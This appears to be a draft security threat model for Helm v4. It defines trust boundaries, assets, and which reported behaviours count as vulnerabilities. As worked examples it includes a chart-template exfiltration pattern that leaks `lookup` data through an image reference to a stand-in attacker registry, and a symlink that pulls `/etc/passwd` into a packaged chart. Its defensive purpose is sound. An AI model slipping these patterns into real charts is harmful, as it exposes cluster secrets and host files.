# Helm Threat Model

**Status:** Draft for maintainer review. Not yet ratified.
**Applies to:** Helm v4: the `helm` CLI and the Go SDK, as of the `main` branch.
**Maintenance:** This is a living document. It tracks `main`, and changes to it go through the normal PR process.

---

## 1. Purpose

Helm's 2019 Cure53 review recorded that "Helm does not implement any sort of security model." In one sense that is still true. Helm hands authentication and authorization entirely to Kubernetes and has no access control of its own. But having no access control is not the same as having no security boundaries. Helm downloads, unpacks, verifies, renders and applies content it did not write and has no reason to trust. Until now the boundaries around that work have not been written down.

This document writes them down for two audiences.

- **Security analysts and Helm maintainers.** It should make in-scope and out-of-scope decisions reproducible. A reporter should be able to read it and predict whether a report will be accepted, and a maintainer should be able to cite it instead of re-arguing the point.
- **Helm users:** chart operators, chart authors, SDK embedders and cluster operators (§3). It should tell them what Helm protects them from, and what they must protect themselves from.

The document spends most of its effort on the **fringes**. The centre is settled: charts are untrusted, and the operator is trusted. Most disputed reports land at the edges. Examples are resource use during rendering (§8), local chart directories (§9), and how charts interact with existing cluster state (§10).

### What this is not

- **Not a risk register.** It does not rank current weaknesses or track their fixes. Appendix A lists scenarios only to show how the model classifies them.
- **Not a claim that Helm has no bugs.** It says what Helm *undertakes* to defend. If Helm falls short of an undertaking, that is a vulnerability to report through [SECURITY.md](SECURITY.md). It is not a reason to change this document.
- **Not a replacement for Kubernetes' security model.** Helm stops at the cluster's authorization boundary.

---

## 2. Scope

**In scope:**
- the `helm` binary
- every package under `pkg/` that is consumed as an SDK: chart loading and rendering, repository and registry access, provenance, plugin acquisition and execution, release storage, and the Kubernetes client wrapper
- the code under `internal/` that implements those packages

**Out of scope:**

| Excluded | Rationale |
|---|---|
| Kubernetes itself: API server, RBAC enforcement, admission, etcd | Helm cannot strengthen the security of the system it runs against. Assurance Case, Caveat 1. |
| What third-party charts deploy | Helm's *handling* of a chart is in scope. Whether a chart deploys something unwise is a matter for its author and the cluster. Assurance Case, Caveat 2. |
| Container images referenced by rendered manifests | Helm emits an image reference. It never fetches or runs the image. |
| Chart repository and registry *server* implementations | Not Helm code. |
| Plugins themselves, once installed | See §7.2. Plugin *acquisition* and *verification* remain in scope. |
| Helm v3 (`dev-v3` and `release-v3.x`) | This document tracks `main`. It does not describe Helm v3 and is not backported. Many principles carry over, but v3 behaviour differs in places (plugin runtimes, plugin verification defaults, post-renderers), and v3 triage is not decided against this document. |
| Helm's own build and release pipeline | A separate supply-chain concern for the project. It is not a property of the software that users run. |
| Test fixtures and example code | Not shipped. |

**Adversary strength.** As in the 2020 Assurance Case, Helm claims to be adequate **against moderate threats**. It does not claim resistance to a well-resourced, state-level adversary, such as one that implants code in the toolchain or breaks cryptography. This limits the claim. It does not excuse ignoring ordinary attacks.

---

## 3. Principals and personas

The whole model follows from one sentence:

> **Helm trusts the operator. Helm does not trust the content the operator points it at.**

The *operator* is whoever invokes Helm: a person at a terminal, a CI job, or a process that embeds the SDK. The operator has already chosen the cluster, the credentials, the values and the target. Helm acts as the operator's agent and cannot meaningfully defend against them. A defect that only works if the operator attacks themselves is not a vulnerability.

### 3.1 Personas

Helm's community [user profiles](https://github.com/helm/community/blob/main/user-profiles.md) map onto security principals as follows.

| Persona (user profile) | Security role | Trusted by Helm? |
|---|---|---|
| **Application Operator**: installs and upgrades charts | The *operator*. Owns the kubeconfig, repository credentials, values and flags. | **Yes** |
| **Application Distributor**: writes and publishes charts | Supplies chart archives: metadata, templates, values, schemas and dependency references. | **No**, even when the operator trusts them personally (§3.3) |
| **Supporting Tool Developer**: plugin author | Supplies code that Helm runs. | **Split.** Untrusted while the plugin is fetched, verified and installed. Trusted once installed (§7.2). |
| **Supporting Tool Developer**: SDK embedder, e.g. a GitOps controller, CI orchestrator or platform API | The operator, for the process that embeds Helm. | **Yes**, but the embedder's *tenants* are not (§11) |
| **Cluster Operator**: runs the Kubernetes cluster | Owns RBAC, admission and the cluster's security. Helm runs inside the cluster operator's policy and cannot widen it. | Outside Helm's model. Helm assumes the cluster enforces its own policy. |
| **Helm Developer** | Maintains Helm. | Out of scope (project supply chain). |

There are also non-persona principals:

| Principal | Trusted? | Notes |
|---|---|---|
| Repository or registry operator | **No** | Supplies index files, chart bytes, provenance files, redirects and error responses. Also holds a network position. |
| Network attacker | **No** | Can read and modify traffic to any endpoint that is not protected by TLS. |
| Kubernetes API server | **Partly** | Authoritative for authorization. Helm treats its responses as well-formed (§12). |

### 3.2 What "untrusted" means for a chart

A chart is **code**, not just data. Its templates are programs in a Turing-complete language (Go `text/template` plus Sprig and Helm functions), and Helm runs them in-process. Treating a chart as untrusted therefore covers three things:

1. Helm must not let chart content escape into the operator's machine: the filesystem, the network, the environment, or arbitrary code execution. See §6.
2. Helm *cannot* fully control how much compute chart content consumes while rendering. See §8.
3. Whatever a chart renders is applied to the cluster with the operator's authority. Kubernetes, not Helm, decides whether that is allowed. See §7.3 and §10.

### 3.3 Trusting the author does not make the content trusted

Operators often install charts from publishers they trust. Helm still treats the content as untrusted, because it usually cannot know that the bytes it received are the bytes that publisher wrote. Indexes are unsigned, provenance is optional, and transport security is the operator's choice (§12). Provenance verification (`--verify`) is the only mechanism Helm offers that ties chart content to a publisher's key.

---

## 4. System model

### 4.1 Trust zones

These zones are carried forward from the 2020 Trail of Bits threat model.

| Zone | Contains |
|---|---|
| **Z1: Content sources** | Chart repositories (HTTP), OCI registries, plugin sources (HTTP, OCI, VCS). |
| **Z2: Operator environment** | The `helm` binary or embedding process, configuration, cache, credential files, keyring, installed plugins, kubeconfig and the local filesystem. |
| **Z3: Cluster** | The Kubernetes API server, release storage, and the resources that Helm manages or reads. |

### 4.2 Components

| Component | Role | Code |
|---|---|---|
| CLI | Parses flags and hands off to the action layer. | `cmd/helm/`, `pkg/cmd/` |
| Action layer | Install, upgrade, rollback, uninstall, template, test. | `pkg/action/` |
| Chart loader | Loads charts from archives or directories. | `pkg/chart/loader/`, `pkg/chart/v2/loader/`, `internal/chart/v3/loader/`, `internal/sympath/` |
| Template engine | Renders Go templates with Sprig and Helm functions (`include`, `tpl`, `lookup`, `.Files`). | `pkg/engine/` |
| Values and schema | Coalesces values, parses `--set`, validates against `values.schema.json`. | `pkg/chart/common/`, `pkg/strvals/` |
| Getters and pushers | Fetch and push charts over HTTP(S) and OCI. | `pkg/getter/`, `pkg/pusher/` |
| Registry client | OCI auth, credential store, pull and push (via oras-go). | `pkg/registry/` |
| Repository client | Index files, `repositories.yaml`. | `pkg/repo/v1/` |
| Downloader and dependency manager | Resolves, fetches and caches charts and dependencies. Writes `Chart.lock`. | `pkg/downloader/`, `internal/resolver/` |
| Provenance | OpenPGP signing and verification of charts and plugins. | `pkg/provenance/`, `internal/plugin/verify.go` |
| Plugin system | Installs, verifies and runs plugins: subprocess and Wasm (Extism) runtimes, with CLI, getter and post-renderer plugin types. | `internal/plugin/`, `pkg/cmd/load_plugins.go` |
| Kubernetes client | Applies manifests (server-side apply by default on install), checks ownership, waits. | `pkg/kube/`, `pkg/action/validate.go` |
| Release storage | Stores release records as Secrets (default), ConfigMaps or SQL. | `pkg/storage/` |

### 4.3 Trust boundaries

| ID | Boundary | What crosses it | Helm's obligation |
|---|---|---|---|
| **B1** | Z1 → Z2 (network fetch) | Index files, chart archives, provenance files, registry manifests and blobs, plugin archives | Read them with bounded memory. Do not let a response decide where bytes are written. Apply the transport security the operator configured. |
| **B2** | Untrusted content → Z2 (parse, unpack, render) | Archive entries, YAML, JSON Schema, templates, chart metadata | Content stays inside the chart: no path escape, no link escape, no reaching the network or filesystem on its own, and no metadata field reinterpreted as a path or as structure. Parsing is bounded. Rendering is covered in §8. |
| **B3** | Z2 → Z3 (apply) | Rendered manifests, release records | Send what the operator asked for, to the cluster the operator selected, under the operator's identity. |
| **B4** | Chart template → Z3 (`lookup`) | Cluster reads started by untrusted template code | Limited strictly by the operator's own RBAC. Helm adds no privilege, and no further restriction (§10.1). |
| **B5** | Z2 → subprocess or Wasm module | Plugins (CLI, getter, post-renderer), VCS commands | The *decision* to run one belongs to the operator. Helm must make sure that decision is reached safely (§7.2). |
| **B6** | Operator identity → Z1 | Repository and registry credentials, client certificates, bearer tokens | A credential reaches only the origin it was configured for. |
| **B7** | Z3 → Z2 (read-back) | Release records, `lookup` results, resource state | Parsed as data. Integrity and confidentiality are delegated to Kubernetes RBAC (§10.5). |

```mermaid
flowchart LR
    subgraph Z1["Z1: Content sources (untrusted)"]
        REPO["Chart repository<br/>index.yaml, .tgz, .prov"]
        OCI["OCI registry"]
        PSRC["Plugin sources<br/>HTTP / OCI / VCS"]
    end

    subgraph Z2["Z2: Operator environment (trusted)"]
        LOADER["Chart loader<br/>unpack + parse"]
        ENGINE["Template engine"]
        CREDS["Credentials, cache,<br/>keyring, kubeconfig"]
        PLUG["Plugins<br/>subprocess / Wasm"]
    end

    subgraph Z3["Z3: Cluster"]
        API["Kubernetes API server"]
        REL["Release storage"]
    end

    REPO -- B1 --> LOADER
    OCI  -- B1 --> LOADER
    PSRC -- B1 --> PLUG
    LOADER -- B2 --> ENGINE
    CREDS -- B6 --> REPO
    CREDS -- B6 --> OCI
    ENGINE -- B3 --> API
    ENGINE -- "B4 lookup" --> API
    API --> REL
    REL -- B7 --> LOADER
    PLUG -. B5: inherits environment and credentials .-> API
```

---

## 5. Assets

Impact levels: **High** means cluster takeover, credential compromise or arbitrary local effects. **Medium** means exposure of sensitive data or tampering with one release. **Low** means limited, recoverable disruption.

| Asset | C | I | A | Helm's role |
|---|---|---|---|---|
| **Rendered manifest integrity**: what Helm applies with the operator's authority | – | High | – | Primary. Untrusted content must not change the manifest in ways the operator did not sanction. Helm protects how the manifest is *produced*, not what the chart author chose to put in it (§7.3). |
| **Operator filesystem and environment** | High | High | – | Primary. Chart content must not read or write outside its chart, or read the process environment. |
| **Kubernetes credentials**: kubeconfig, `HELM_KUBETOKEN`, service-account identity | High | High | – | Shared. Helm must not leak them across B6. It deliberately passes them to plugins (§7.2). |
| **Repository and registry credentials** | High | – | – | Primary for *scope* (which origin receives them). Secondary for protection *at rest*, which is the operating system's job (§12). |
| **Provenance and signature guarantees** | – | High | – | Primary. A verification that fails open is worse than none. |
| **Helm and SDK-host process availability** | – | – | Medium (CLI) / High (SDK host) | Primary for parsing (§8.1). Best-effort for rendering (§8.2). |
| **Cluster data readable via `lookup`** | High | – | – | Limited by the operator's RBAC, by design (§10.1). |
| **Release records**: rendered manifests and values, often including secrets | High | High | Medium | Shared. Helm stores them. Kubernetes RBAC protects them (§10.5). |
| **Chart and index cache** | – | Medium | – | Primary. A cache entry must not stand in for content it does not match. |

---

## 6. What Helm defends against (in scope)

A report in one of these classes is a vulnerability. Each class is stated as an undertaking, with public precedent where there is one.

### 6.1 Untrusted content must not escape the chart *(B2)*

Loading, unpacking or installing untrusted content (chart archives, plugin archives, dependency archives) must not read or write outside the intended directory by any means. That includes `../` traversal, absolute paths, Windows drive letters, symbolic or hard links, and metadata fields that are interpolated into a path.

*Precedent:* CVE-2026-35206 (chart extraction root bounds), CVE-2026-35204 (path traversal in plugin metadata), CVE-2025-53547 (symlink-redirected write during dependency update), TOB-HELM-011 (dependency `alias` path traversal, now restricted to `^[a-zA-Z0-9_-]+$`).

*Current controls:*
- Chart archives are loaded into memory as buffered files rather than extracted to disk.
- Absolute paths, `..` prefixes and drive-letter paths are rejected.
- Link entries in archives are never followed.
- Plugin names must match `^[A-Za-z0-9_-]+$`.

This undertaking applies to content Helm received as **untrusted**. Directories the operator supplies are covered in §9.

### 6.2 Untrusted content must not reach the network, filesystem or environment by itself *(B2)*

Chart content must not make Helm fetch a URL, read a local file, or read process state of the content's choosing. The operator decides what Helm fetches and reads. If a chart names an external reference and Helm follows it, that is a server-side request forgery or local-file-read primitive, not a feature. This applies to every place chart content is interpreted: templates, schemas, metadata and dependency declarations.

*Current controls:*
- `env` and `expandenv` are removed from the Sprig function map, so templates cannot read the environment.
- Go `text/template` and Sprig provide no filesystem or network primitives.
- `.Files` only exposes files loaded as part of the chart.
- `getHostByName` returns an empty string unless the operator passes `--enable-dns`.

The deliberate exception is `lookup`, which reads the cluster under the operator's RBAC (§10.1).

### 6.3 Verification must not fail open *(B1, B2)*

Where Helm offers an integrity check (chart provenance, plugin signatures, digests), it must actually perform it, it must fail closed, and it must bind the bytes that are then used. A check that passes on malformed input, verifies one copy and then uses another, or treats missing provenance as success *when verification was requested*, is a vulnerability however narrow the trigger.

The bar is *"the check did what it claimed"*, not *"the check exists"*. Missing provenance when none was requested is not a failure (§12).

*Precedent:* CVE-2026-35205 (plugin verification failing open).

*Current controls:*
- `pkg/provenance`: OpenPGP signatures over a SHA-256 digest of the archive. This applies to HTTP and OCI charts.
- `helm plugin install --verify` defaults to **true**.

### 6.4 Cached content must match what it claims to be *(B1)*

A cache entry keyed by an identity, such as a digest, must contain content that matches that identity. Content from one source must not fill a cache slot that is later trusted on behalf of another source.

### 6.5 Credentials must reach only their configured origin *(B6)*

A credential the operator attached to one repository or registry must not be sent anywhere else. That includes redirect targets, other hosts, ports or schemes, and other registries that happen to share a client. The same applies to *transport* settings: a relaxation the operator scoped to one endpoint (plaintext HTTP, a custom CA, skipping TLS verification) must not quietly extend to another. Getter plugins receive the credentials configured for the URL they are handling, and no others.

*Precedent:* CVE-2021-32690 (credentials passed to an unintended domain).

*Current controls:* `pkg/getter` attaches basic auth only when the scheme **and** host-with-port match the configured repository URL. The exception is when the operator sets `--pass-credentials`. Go's HTTP client strips `Authorization` on cross-host redirects.

### 6.6 Parsing untrusted input must be bounded *(B1, B2, B7)*

Parsing or decoding attacker-influenced input must not consume unbounded memory or crash the process unrecoverably. Attacker-influenced input includes archives, index files, `Chart.yaml`, values, schemas, `--set` strings and release records read back from the cluster. See §8.1 for how this is judged.

*Precedent:* CVE-2022-23524, CVE-2022-23525, CVE-2022-23526, CVE-2022-36055, CVE-2025-32386, CVE-2025-32387, CVE-2025-55198, CVE-2025-55199.

### 6.7 Untrusted metadata must not become structure

Fields in `Chart.yaml`, `index.yaml`, `plugin.yaml` and provenance files are data. Where such a field is interpolated into a path, a YAML document, a command line, a template, or terminal output, it must be validated or escaped first. Duplicate or conflicting entries must not be resolved silently in a way that lets one party shadow another.

*Precedent:* TOB-HELM-004, TOB-HELM-011, TOB-HELM-012, CVE-2021-21303 (unescaped chart metadata in terminal output), CVE-2020-15184–15187 (plugin and metadata validation).

---

## 7. What Helm does not defend against (out of scope)

These close reports. Each is a decision about where the boundary lies, not a judgement about how hard the attack is.

### 7.1 An attacker who is already the operator

If an exploit requires running code as the operator, writing to the operator's home directory or config, setting the operator's environment, or changing files Helm is about to read, then the attacker has already won and Helm is not the control that failed. This covers:

- reading credentials, cache or kubeconfig from the operator's filesystem
- replacing a plugin or keyring that Helm will use
- setting `HELM_*` or `KUBECONFIG` in the operator's environment
- tampering with a chart directory the operator owns (§9)

Shared CI runners and shared machines are a deployment choice. Isolating co-tenants is the job of the operating system and the CI platform.

### 7.2 A plugin running after the operator installed it

Plugins run arbitrary code by design. `helm plugin install` is an explicit decision to run someone else's code with the operator's privileges. The 2020 Assurance Case says: *"As plugins are user-supplied, Helm does NOT make any assertions about their security."* That holds for every plugin type (CLI, getter, post-renderer) and both runtimes.

This gives the sharpest test in the model:

> **Does the reported behaviour give the attacker a capability they did not already have?**

A malicious plugin that exfiltrates `KUBECONFIG` is the documented consequence of installing it. So is a getter plugin that leaks the credentials Helm handed it.

**The Wasm runtime is not a security boundary against a malicious plugin.** It limits filesystem and network access according to the plugin's manifest. CLI plugins still receive the process environment, including Kubernetes credentials. A plugin escaping the Wasm sandbox is therefore hardening, not a vulnerability. This may change if Helm ever documents the sandbox as a boundary.

*In scope, by contrast:* anything that goes wrong **before** the decision takes effect. Examples are an archive escaping the plugin directory during extraction, `--verify` failing open, or a plugin name that shadows a built-in command. These defeat the gate rather than walking through it.

### 7.3 What a chart legitimately deploys

A chart may create privileged workloads, `ClusterRole`s and bindings, admission webhooks, CRDs, hooks or Jobs. If the operator had the RBAC to create them, the boundary that allowed it belongs to Kubernetes. Helm is a client faithfully submitting the operator's request. Helm does not audit manifests for danger. Doing so would duplicate admission control and would be trivially bypassed with `kubectl`. Assurance Case Caveats 1 and 2.

Operators who need policy on chart output should enforce it in the cluster (admission control) or in their pipeline (rendering with `helm template` and checking the output before applying it).

### 7.4 Kubernetes' own security

RBAC correctness, API server hardening, etcd encryption, how Secrets are stored, and image provenance are all out of scope.

### 7.5 Resource use proportional to what the operator asked for

A large chart that the operator chose to install, taking a long time or a lot of memory, is not an attack. Rendering is covered separately in §8.2.

### 7.6 Protocol behaviour owned by a dependency

Helm hands whole protocols to dependencies: OCI distribution to `oras-go`, HTTP semantics to `net/http`, Kubernetes transport to `client-go`. Where the specification allows a behaviour, honouring it is conformance. Where a dependency implements it unsafely, the defect belongs to the dependency, and the fix is to update it.

**This argument is narrower than it looks.** It decides whose *responsibility* a behaviour is, not who currently happens to prevent it. If Helm's own code builds the destination, chooses the limit, or decides what to trust, then a dependency that happens to block the attack today does not discharge Helm's obligation.

### 7.7 A precondition stronger than the impact

Before treating a path as an attack vector, ask what position the attacker must already hold. A registry that can redirect Helm is a registry the operator authenticated to, and it can collect that credential simply by asking for it. The redirect adds reach, not access. Where the precondition already gives more than the outcome, there is no vector.

---

## 8. Resource consumption: parsing versus rendering

Resource exhaustion is the largest single category of incoming reports, and the one where a written position saves the most time. Helm's position differs sharply between **parsing** untrusted input and **running** untrusted templates.

### 8.1 Parsing and loading: bounded, and in scope

Unbounded memory growth or unrecoverable crashes while *parsing* untrusted input are in scope (§6.6). This is not because a CLI crash matters much. It is because `pkg/` is used as an SDK by long-lived, multi-tenant processes, where an uncapped allocation is a denial of service against unrelated tenants (§11). The CVE-2022-23525 advisory frames the impact exactly this way: an SDK application "can suffer a Denial of Service when that input causes a panic that cannot be recovered from."

This position **supersedes** the 2020 Trail of Bits assessment, which held that memory limits on Helm inputs were "not valid", and its "Denial of Service: Not Applicable" control rating. Since then the project has implemented limits and made them tunable rather than leaving them out.

**The test is "is it bounded?", not "does it still crash?"**

> The operator is responsible for providing a sufficiently resourced environment. Helm is responsible for preventing unconstrained resource usage.

Both halves apply:

- **An unbounded path is a defect even without a proof of concept.** Being unconstrained is the finding.
- **A bounded path is not a defect just because the bound is high.** Helm's deployment envelope runs from small sidecars to large build agents, and legitimate inputs are genuinely large. A report whose remaining claim is "the default still exceeds my container limit" is asking Helm to choose the operator's memory budget.

A fix normally takes the form of a **tunable limit with a deliberately large default**. `loader.MaxDecompressedChartSize` (100 MiB aggregate, exported) is the model. Where possible, prefer a fix that removes the cost entirely, such as streaming or charging the cost against an existing budget. Two further requirements:

- **A bound must be legible.** A limit on input size is not a limit on the memory used to process that input. Where the two differ by a large factor, publishing the input limit alone does not meet the obligation.
- **A bound must be enforced, not merely offered.** Check where the limit is enforced, not where it is configured.

Existing bounds include:
- `MaxDecompressedChartSize`: 100 MiB, covering archives and directory loads
- `strvals.MaxIndex`: 65536
- `strvals.MaxNestedNameLevel`: 30

### 8.2 Rendering: Helm cannot bound it

**Position (proposed, needs ratification):**

> Chart templates are programs in a Turing-complete language, run in-process. Helm does not and cannot guarantee that rendering an untrusted chart terminates, or that it completes within any particular amount of memory or CPU. Excessive time or memory consumption *during template rendering* is not a vulnerability.

The reasoning:

1. **Turing-completeness.** Go templates combined with recursion (`include`, `tpl`), iteration (`range`, `until`, `seq`) and string construction can express unbounded computation and unbounded output. No finite set of guards closes that class. A guard on one construct pushes the attacker to another.
2. **In-process execution.** Rendering runs on goroutines inside the Helm or SDK-host process. Go cannot pre-empt or kill a running template, and the render context does not interrupt template execution. In the current engine the context is used for `lookup`, not for cancellation. Once rendering has started, a deadline cannot reliably reclaim it.
3. **Meaningful defaults are impossible.** Legitimate charts vary by orders of magnitude in rendered size and compute. A cap tight enough to protect a small sidecar breaks real charts.

It follows that:

- **Existing guards are hardening, not boundaries.** `include` has a depth guard (1000 per template name), and parsing limits apply before rendering starts. They make accidental runaway charts fail sooner and more clearly. Gaps in them, or new constructs that avoid them, are welcome as ordinary public pull requests rather than security advisories.
- **One exception is under discussion:** fatal runtime errors that `recover()` cannot catch, such as Go stack overflow. Unlike slow rendering, they terminate the whole host process instantly with no chance to clean up. CVE-2022-23524 treated this class as a vulnerability in value *parsing*. Whether it gets advisory treatment *during rendering* is open question 1 (§15).
- **Parsing does not become rendering by moving it into a template.** The §8.1 obligations still apply to Helm-owned code that templates call into. The position in §8.2 covers computation the *chart author wrote*, not unbounded behaviour inside a Helm parser that a template happens to invoke.

**What this means for users:**

| Persona | Guidance |
|---|---|
| Application Operator (CLI) | A chart that hangs or exhausts memory is a defective or hostile chart. Interrupt it. Helm has touched nothing in the cluster until rendering finishes. |
| SDK embedder rendering charts on behalf of others | **Isolate rendering.** Run untrusted renders in a separate process (or container) with OS-enforced memory and CPU limits and a wall-clock timeout, and kill that process on timeout. `GOMEMLIMIT` and context deadlines are not enough. Do not render one tenant's chart in a process that serves another tenant's requests. |
| CI pipelines | Run Helm with job-level resource limits and timeouts, as for any build step that runs third-party code. |

A future out-of-process or sandboxed rendering engine could change this position. Until one exists, the position above stands.

---

## 9. Local content: archives versus directories

Helm treats the *form* of a chart as a trust signal.

| How the chart reaches Helm | Trust | Consequence |
|---|---|---|
| **Archive** (`.tgz`) from a repository, registry or local file | Untrusted | §6.1 applies in full. Links are never followed. Only unpacked charts resolve dependencies. Commands that resolve dependencies refuse archives with `only unpacked charts can be updated`. |
| **Directory the operator authored or adopted** (their own working tree, a git checkout, a directory copied in by hand) | Operator-supplied | The contents are files the operator already has. The directory loader follows symlinks (`internal/sympath`), including symlinks that leave the directory. `helm package` on a directory containing `ln -s /etc/passwd ./readme` includes a file the operator could have copied in by hand. This is not a vulnerability. Cure53 HLM-01-001. |
| **Directory Helm wrote from untrusted content** (for example, Helm extracting downloaded content into a directory it manages) | Untrusted | Content that arrives over the network and is then written into a directory Helm manages is **not** operator-supplied. A link or reference that escapes at that point is in scope under §6.1. |

The line is easy to get wrong. The question is not "is it a directory?" but **"did the operator, or untrusted content, decide what is in it?"** Helm cannot tell an operator-authored directory from one the operator cloned from a stranger. Once an operator runs Helm against a directory as their working tree, they have adopted its contents. Operators should review third-party chart sources before treating them as their own working tree, just as they would review any third-party code before building it.

---

## 10. Interaction with cluster state

Charts do not only create resources. They can read and affect what is already in the cluster. Users frequently misunderstand this, so it is stated explicitly here.

### 10.1 Charts can read existing cluster resources (`lookup`)

`lookup` gives template code a dynamic client under the operator's credentials. A chart can read **any object the operator can read**, including Secrets in other namespaces. There is no allowlist and no prompt. This is by design (ToB TM07, accepted).

Whether `lookup` talks to the cluster depends on the mode:

| Invocation | `lookup` behaviour |
|---|---|
| `helm install` / `helm upgrade` | **Live**, against the cluster |
| `--dry-run=server`, `helm template --validate` | **Live** |
| `helm template` (default), `--dry-run` / `--dry-run=client` | Returns an empty result. No cluster access. |
| `helm lint` | Returns an empty result |

**Exfiltration requires a channel.** Data read by `lookup` lands in rendered output. From there it can leave in several ways:
- through an image reference that the kubelet resolves against an attacker-controlled registry (`image: attacker.example/{{ ... }}`)
- through a workload the chart deploys
- through a resource that less-privileged users can read
- through rendered manifests that a pipeline publishes or commits

**Operator guidance:**
- Install untrusted charts with credentials scoped to what the chart needs.
- Review the output of `helm template --validate`, or a server-side dry run, before applying.
- Enforce image-registry policy with admission control.

### 10.2 Charts can attempt to modify existing resources, but are not silently given them

A chart can render a manifest that names an existing resource. Before applying, Helm checks ownership. A resource that already exists and is not annotated as belonging to *this* release (`meta.helm.sh/release-name`, `meta.helm.sh/release-namespace`) causes the install or upgrade to fail. The operator can override this with `--take-ownership`. Uninstall deletes only resources recorded in the release, and honours `helm.sh/resource-policy: keep`.

*Proposed position:* the ownership check is a **safety control** that prevents a chart from accidentally or deliberately overwriting resources belonging to another release or to no release. Bypassing it without `--take-ownership` would be treated as a vulnerability. It is not a substitute for RBAC: an operator with write access to a resource can always modify it through other means, and `--take-ownership` gives up the protection entirely.

Server-side apply is the default for `helm install`. With `--server-side=auto`, upgrade and rollback reuse the release's previous method. `--force-conflicts` and `--force-replace` are operator choices that override field ownership.

### 10.3 Hooks and tests run in the cluster

Chart hooks and `helm test` create chart-authored resources, typically Pods and Jobs, which run in the cluster with whatever service account the chart specifies. This is chart content applied with the operator's authority (§7.3). Helm makes no claim about what those workloads do.

### 10.4 CRDs are install-only and cluster-scoped

CRDs in a chart's `crds/` directory are installed before other resources and only if they do not already exist. Helm never upgrades or deletes them. CRDs are cluster-wide, so installing a chart with CRDs affects every namespace. This is by design. CRD policy belongs to the cluster operator.

### 10.5 Release records are trusted state

Release records hold the rendered manifests and values for each revision. They are JSON, gzip-compressed and base64-encoded (encoding, **not** encryption) and stored in the release namespace by default.

- **Confidentiality.** Anyone who can read Secrets (or ConfigMaps, depending on the driver) in the release namespace can read every past revision, including secret values passed through charts. This is delegated to Kubernetes RBAC.
- **Integrity.** Anyone who can write those objects can change what Helm considers deployed. That influences later `upgrade` and `rollback` operations and anything that reads release history. *Proposed position:* write access to release storage is equivalent to control over the release, and is out of scope as an integrity attack. Kubernetes RBAC is the boundary. Decoding a release record is still **parsing** under §6.6, so a record that crashes or exhausts the reading process is in scope. This matters most for SDK hosts that list releases across namespaces.

---

## 11. CLI and SDK: the same code, different blast radius

|  | Interactive CLI | Embedded SDK |
|---|---|---|
| Process lifetime | Seconds | Days |
| Blast radius of a crash | One command, which the operator reruns | Every tenant of the host process |
| Credentials in play | One developer's kubeconfig | A service account, often broadly scoped |
| Operator present? | Yes: sees errors and can intervene | No |

**Judge severity against the SDK case.** A crash the operator watches happen is minor. The same defect reached through a controller is a denial of service against unrelated workloads.

**The embedder's own design choices are out of scope.** Suppose an embedder gives Helm a cluster-admin service account and renders charts submitted by untrusted tenants. The excess privilege, the lack of render isolation (§8.2) and the lack of tenant separation are the embedder's decisions. Helm cannot know what authority is appropriate. What Helm owes the embedder is §6 in full: untrusted input cannot subvert the library itself.

**Embedder checklist:**
- Give each tenant its own Kubernetes credentials, scoped to its namespaces.
- Render untrusted charts in an isolated, resource-limited process (§8.2).
- Do not register custom template functions that expose host state to charts. Functions supplied through the SDK run with the host's full privileges.
- Configure repository and registry credentials per tenant rather than process-wide.
- Treat release storage as tenant data, and protect it with RBAC.

---

## 12. Known non-guarantees

These properties are **by design or long-standing**. They are listed here so they are not reported again as new findings. "Listed here" means "known and accepted", not "permanently refused". Changing them is a feature discussion, not a vulnerability report.

| Property | Detail | Source |
|---|---|---|
| **Chart provenance is opt-in** | `--verify` defaults to **false** for `install`, `upgrade`, `pull`, `template` and dependency commands. This covers HTTP and OCI. Without `--verify`, a missing signature is not an error. Plugins differ deliberately: `helm plugin install --verify` defaults to **true**, because a plugin is code. Local-directory plugin installs are not verified. | ToB TM03 |
| **`index.yaml` is not signed** | Indexes carry per-chart digests but no signature over the index. Whoever serves the index can point a chart download at a URL of their choice. Provenance still protects the chart *if* the operator verifies. | ToB TM01 |
| **`Chart.lock` digests cover metadata, not content** | The lock digest is computed over the resolved dependency list (names, versions, repositories), not over the dependency archives. It detects drift in *what* was requested, not tampering with *what was downloaded*. | — |
| **Transport security is the operator's choice** | Helm ships no default repositories. It uses plaintext HTTP if a repository URL says `http://`, uses plaintext OCI with `--plain-http`, and honours `--insecure-skip-tls-verify`. HTTP redirects follow Go's default policy, which allows cross-host redirects. Credentials are not forwarded across hosts (§6.5). | ToB TM02 |
| **Index freshness is not checked** | A cached index can be arbitrarily old. Helm does not enforce a time-to-live. | ToB TM08 |
| **Credentials at rest are protected by the OS** | `repositories.yaml` holds credentials in cleartext. The registry config is a Docker-style config file, which uses OS-native credential helpers when available and falls back to plaintext. Helm does not encrypt these files or check their permissions. | ToB TM04, TM05 |
| **`lookup` is limited only by the operator's RBAC** | See §10.1. | ToB TM07 |
| **Cluster responses are trusted as well-formed** | Helm parses what the API server returns without treating it as adversarial. Release records are the exception for parsing bounds (§10.5). | ToB TM10 |
| **No repository allow or deny list** | Administrators cannot centrally restrict which repositories an operator may use. | ToB TM09 |
| **No audit trail** | Helm does not durably record where a chart came from, its digest, or which subcharts were resolved. | ToB TM06 |
| **Plugins are not sandboxed against their own author** | Subprocess plugins inherit the full environment, including `HELM_KUBETOKEN` and `KUBECONFIG`. Getter plugins also receive the repository credentials for the URL. Wasm plugins are limited in filesystem and network access but still receive the environment. See §7.2. | Assurance Case |
| **Template rendering is not resource-bounded** | See §8.2. | — |
| **Release records are encoded, not encrypted** | See §10.5. | — |
| **CRDs are never upgraded or removed** | See §10.4. | — |
| **DNS lookups from templates are opt-in** | `getHostByName` is disabled unless `--enable-dns` is passed. With it enabled, templates can make arbitrary DNS queries from the operator's network position. That is a deliberate operator choice. | CVE-2023-25165 |

---

## 13. Responsibilities by persona

A summary of where Helm's responsibility ends and the user's begins.

| Persona | Helm guarantees | You are responsible for |
|---|---|---|
| **Application Operator** | Untrusted charts cannot write outside the chart, read your files or environment, or reach the network by themselves (§6). Credentials go only to the origin you configured them for. Requested verification fails closed. | Choosing chart sources. Using `--verify` where publishers sign. Using HTTPS. Scoping the credentials Helm runs with. Reviewing rendered output for untrusted charts. Vetting plugins before installing them. Protecting your config directory. |
| **Application Distributor** | Your chart is rendered and applied as written. Provenance you publish is checked correctly when consumers ask for it. | Signing charts. Not embedding secrets in charts. Using `lookup` sparingly and documenting it. Remembering that consumers see `lookup` as a reason for scrutiny. |
| **Plugin author** | A verified plugin installs exactly as signed, inside the plugin directory. | Your plugin runs with the user's full authority. Treat the environment and credentials it receives accordingly. |
| **SDK embedder** | The §6 undertakings hold inside your process. Parsing is bounded (§8.1). | Tenant isolation, per-tenant credentials, render isolation (§8.2), and any custom template functions you register (§11). |
